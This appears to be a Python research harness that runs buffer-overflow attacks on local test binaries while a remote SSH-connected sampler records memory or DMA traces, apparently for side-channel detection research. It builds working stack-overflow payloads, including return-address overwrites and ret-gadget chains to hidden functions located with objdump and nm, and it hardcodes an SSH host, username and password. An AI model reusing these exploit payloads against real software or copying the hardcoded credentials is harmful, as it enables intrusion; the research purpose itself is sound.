#!/usr/bin/env python3
import subprocess, paramiko, time, os, signal, sys, struct
from pathlib import Path
BASE = Path('/home/riscv/PCIeDMA/clean6-repro-20261206/run_20261206')
TDIR = Path('/tmp/opencode')
DUR = float(os.environ.get('SERIES_DUR', '10'))
PREFIX = os.environ.get('SERIES_PREFIX', 'timeseries3')
WARM = 1.0

ssh = paramiko.SSHClient(); ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
ssh.connect('166.111.238.97', username='uisrc', password='root', timeout=10)
sftp = ssh.open_sftp()
sftp.put(str(TDIR/'probe_series2.py'), '/tmp/probe_series2.py')

def ret_gadget(binary):
    out = subprocess.check_output(['objdump','-d',binary], text=True)
    for line in out.splitlines():
        if line.strip().endswith(('ret','retq')):
            return int(line.split(':')[0].strip(), 16)
    raise SystemExit('no ret gadget')

def hold_loop(binary):
    import re
    out = subprocess.check_output(['objdump','-d',binary], text=True)
    for line in out.splitlines():
        m = re.search(r'jmp\s+([0-9a-f]+)', line)
        if m and ':' in line:
            try:
                addr = int(line.split(':')[0].strip(), 16)
            except ValueError:
                continue
            if int(m.group(1), 16) == addr:
                return addr
    raise SystemExit('no hold loop')

def not_called(binary, name='not_called'):
    out = subprocess.check_output(['nm',binary], text=True)
    for line in out.splitlines():
        if line.endswith(' ' + name):
            return int(line.split()[0], 16)
    raise SystemExit('no ' + name)

def one(label, binary, kind, rep):
    binary = str(Path(binary).resolve())
    addr = TDIR/f'shim_{label}_{rep}.txt'
    if addr.exists(): addr.unlink()
    env = dict(os.environ, LD_PRELOAD=str(TDIR/'libshim.so'), SHIM_ADDRS=str(addr))
    p = subprocess.Popen(['taskset','-c','0',binary], stdin=subprocess.PIPE,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                         env=env, start_new_session=True)
    ok = False
    for _ in range(60):
        if addr.exists() and addr.stat().st_size > 0:
            ok = True; break
        if p.poll() is not None: break
        time.sleep(0.05)
    if not ok:
        print(label, rep, 'no addr file', flush=True); return False
    time.sleep(WARM)
    tgt = TDIR/f'targets_{label}_{rep}.txt'
    r = subprocess.run(['sudo','-n','python3',str(TDIR/'make_targets2.py'),str(p.pid),str(addr),str(tgt)],
                       capture_output=True, text=True)
    if r.returncode != 0:
        print(label, rep, 'map failed', r.stderr[:200], flush=True)
        os.killpg(os.getpgid(p.pid), signal.SIGKILL); p.wait(); return False
    sftp.put(str(tgt), f'/tmp/targets_{label}_{rep}.txt')
    cmd = f'python3 /tmp/probe_series2.py /tmp/targets_{label}_{rep}.txt {DUR}'
    stdin, stdout, stderr = ssh.exec_command(cmd, timeout=int(DUR)+60)
    header = stdout.readline()
    # sampler is now running; flush LLC, then trigger the attack
    time.sleep(1.4)
    subprocess.run(['taskset','-c','0',str(TDIR/'flush_prog')], check=False)
    time.sleep(0.7)
    if kind == 'easy01':
        payload = b'A'*128 + struct.pack('<Q', 0xdeadbabebeefc0de)
    elif kind == 'easy02':
        payload = b'A'*(128+8) + struct.pack('<Q', ret_gadget(binary)) + struct.pack('<Q', not_called(binary))
    elif kind == 'overflow1':
        payload = b'A'*520 + struct.pack('<Q', not_called(binary, 'hidden_print')) + struct.pack('<Q', hold_loop(binary))
    else:
        raise SystemExit('unknown kind')
    try:
        p.stdin.write(payload); p.stdin.flush()
    except BrokenPipeError:
        pass
    data = header + stdout.read().decode()
    (BASE/f'data/{PREFIX}_{label}_{rep}.csv').write_text(data)
    n = len(data.splitlines()) - 1
    os.killpg(os.getpgid(p.pid), signal.SIGKILL); p.wait()
    time.sleep(1.5)
    print(label, rep, 'rows', n, flush=True)
    return True

if __name__ == '__main__':
    for spec in sys.argv[1:]:
        label, binary, kind, reps = spec.split(':')
        for r in range(1, int(reps)+1):
            one(label, binary, kind, r)
    sftp.close(); ssh.close()
